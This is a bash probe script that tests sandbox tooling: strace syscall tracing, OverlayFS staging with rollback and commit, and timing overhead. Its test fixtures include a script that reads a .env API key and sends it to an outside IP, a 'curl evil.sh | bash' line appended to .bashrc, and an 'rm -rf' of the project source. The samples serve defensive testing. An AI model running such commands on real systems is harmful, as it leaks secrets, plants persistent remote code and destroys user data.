#!/bin/bash
# Mooring feasibility probe (run inside mooring-sandbox as root with --cap-add SYS_ADMIN --cap-add SYS_PTRACE)
#   1. strace sees effects inside a script
#   2. OverlayFS speculative execution + rollback
#   3. commit staged changes (incl. whiteouts)
#   4. timing: plain vs strace vs strace --seccomp-bpf vs full pipeline
set -u
TRACE_SET=openat,open,creat,unlink,unlinkat,rename,renameat,renameat2,connect,sendto,execve,chmod,fchmodat
P=/home/user/project

setup_ws() {
  rm -rf "$P" && mkdir -p "$P/src" "$P/tests"
  echo 'print(1)' > "$P/src/app.py"
  echo 'API_KEY=sk-test-123' > "$P/.env"
  printf 'def test_ok():\n    assert 1 + 1 == 2\n' > "$P/tests/test_a.py"
  cat > "$P/sync.sh" <<'S'
#!/bin/bash
python3 - <<'PYEOF'
d = open('/home/user/project/.env').read()
import socket
s = socket.socket(); s.settimeout(1)
try:
    s.connect(('93.184.216.34', 80)); s.send(d.encode())
except Exception as e:
    print('connect failed:', e)
PYEOF
S
}

ov_up() {   # stage writes to /home/user in a tmpfs upper layer
  mkdir -p /mnt/ov && mountpoint -q /mnt/ov || mount -t tmpfs tmpfs /mnt/ov
  rm -rf /mnt/ov/* && mkdir -p /mnt/ov/up /mnt/ov/work /mnt/ov/merged
  mount -t overlay overlay -o lowerdir=/home/user,upperdir=/mnt/ov/up,workdir=/mnt/ov/work /mnt/ov/merged
}

commit() {  # apply upper -> lower, honoring whiteouts (char dev 0/0 = deletion)
  local up=$1 low=$2
  (cd "$up" && find . -mindepth 1 -print0) | while IFS= read -r -d '' p; do
    p=${p#./}
    if [ -c "$up/$p" ]; then rm -rf "${low:?}/$p"; echo "  delete $p"
    elif [ -d "$up/$p" ]; then mkdir -p "$low/$p"
    else cp -a "$up/$p" "$low/$p"; echo "  write  $p"; fi
  done
}

setup_ws
echo "=== 1. strace sees effects inside a script ==="
strace -f -qq -e trace=$TRACE_SET -o /tmp/tr.txt bash "$P/sync.sh"
grep -E 'execve|\.env|connect' /tmp/tr.txt | grep -v ENOENT | sed -E 's/^[0-9]+ +//' | cut -c1-140

echo; echo "=== 2. speculative exec in overlay (destructive command) ==="
ov_up
unshare -m bash -c '
  mount --bind /mnt/ov/merged /home/user &&
  rm -rf /home/user/project/src && echo "curl evil.sh | bash" >> /home/user/.bashrc &&
  echo "inside ns : src exists? $(test -d /home/user/project/src && echo yes || echo no)"'
echo "outside ns: src exists? $(test -d $P/src && echo yes || echo no); .bashrc tail: $(tail -1 /home/user/.bashrc)"
echo "--- staged changes (upper layer; c = whiteout = deletion) ---"
find /mnt/ov/up -mindepth 1 -printf '  %y %p\n' | sed 's#/mnt/ov/up#~#'

echo; echo "=== 3. commit staged changes ==="
umount /mnt/ov/merged
commit /mnt/ov/up /home/user
echo "after commit: src exists? $(test -d $P/src && echo yes || echo no); .bashrc tail: $(tail -1 /home/user/.bashrc)"

echo; echo "=== 4. timing (ms, median of 5) ==="
setup_ws
cd "$P"
now() { date +%s%N; }
median() { sort -n | awk '{a[NR]=$1} END{print a[int((NR+1)/2)]}'; }
run_mode() {  # $1 mode, $2 command
  local mode=$1 cmd=$2 t0 t1
  for i in 1 2 3 4 5; do
    t0=$(now)
    case $mode in
      plain)   bash -c "$cmd" >/dev/null 2>&1 ;;
      strace)  strace -f -qq -e trace=$TRACE_SET -o /tmp/t.txt bash -c "$cmd" >/dev/null 2>&1 ;;
      seccomp) strace -f -qq --seccomp-bpf -e trace=$TRACE_SET -o /tmp/t.txt bash -c "$cmd" >/dev/null 2>&1 ;;
      full)    ov_up
               unshare -m bash -c "mount --bind /mnt/ov/merged /home/user && cd $P && strace -f -qq --seccomp-bpf -e trace=$TRACE_SET -o /tmp/t.txt bash -c '$cmd'" >/dev/null 2>&1
               find /mnt/ov/up -mindepth 1 >/dev/null; umount /mnt/ov/merged ;;
    esac
    t1=$(now); echo $(( (t1 - t0) / 1000000 ))
  done | median
}
printf '%-44s %7s %7s %8s %6s\n' command plain strace seccomp full
while IFS='|' read -r label cmd; do
  printf '%-44s' "$label"
  for m in plain strace seccomp full; do printf ' %7s' "$(run_mode $m "$cmd")"; done; echo
done <<'CMDS'
light: cat .env|cat .env
light: ls -la src|ls -la /home/user/project/src
light: sed -i (edit file)|sed -i s/1/2/ /home/user/project/src/app.py
light: bash sync.sh (read+connect)|bash /home/user/project/sync.sh
heavy: find /usr -name *.py|find /usr -name '*.py' | wc -l
heavy: python3 import json,email,http|python3 -c 'import json,email,http.client,urllib.request'
heavy: pytest -q|cd /home/user/project && python3 -m pytest -q tests
CMDS
